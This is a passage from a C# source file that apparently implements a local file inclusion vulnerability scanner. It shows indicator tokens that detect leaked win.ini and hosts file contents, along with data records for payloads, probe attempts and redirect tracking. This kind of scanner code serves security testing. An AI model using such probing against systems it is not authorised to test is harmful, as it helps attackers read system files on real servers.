        new("[mci extensions]", "win.ini:[mci extensions]"),
        new("for 16-bit app support", "win.ini:16-bit support marker"),
        new("127.0.0.1", "hosts:localhost marker"),
        new("localhost", "hosts:localhost token")
    ];

    private sealed record LfiPayload(string Value, string OsFamily);

    private sealed record ProbeHttpResult(
        HttpStatusCode InitialStatusCode,
        HttpStatusCode FinalStatusCode,
        string FinalUrl,
        string RedirectLocation,
        int RedirectHops,
        bool AuthRedirectLikely,
        string ResponseBody,
        IReadOnlyList<string> RedirectChain);

    private sealed record ProbeAttempt(
        int Index,
        string Method,
        string RequestUrl,
        string FinalUrl,
        string RequestBody,
        string Payload,
        string PayloadOsFamily,
        bool Success,
        HttpStatusCode? InitialStatusCode,
        HttpStatusCode? FinalStatusCode,
        string RedirectLocation,
        int RedirectHops,
        bool AuthRedirectLikely,
        IReadOnlyList<string> RedirectChain,
        string Error,
        IReadOnlyList<string> MatchedIndicators,
        string ResponseSnippet);

    private sealed record IndicatorToken(string Token, string Label);

    private sealed record LfiAnalysis(
        bool IsFinding,
        string Indicator,
        IReadOnlyList<string> MatchedIndicators)
    {
        public static readonly LfiAnalysis NoMatch = new(false, string.Empty, []);
    }
}
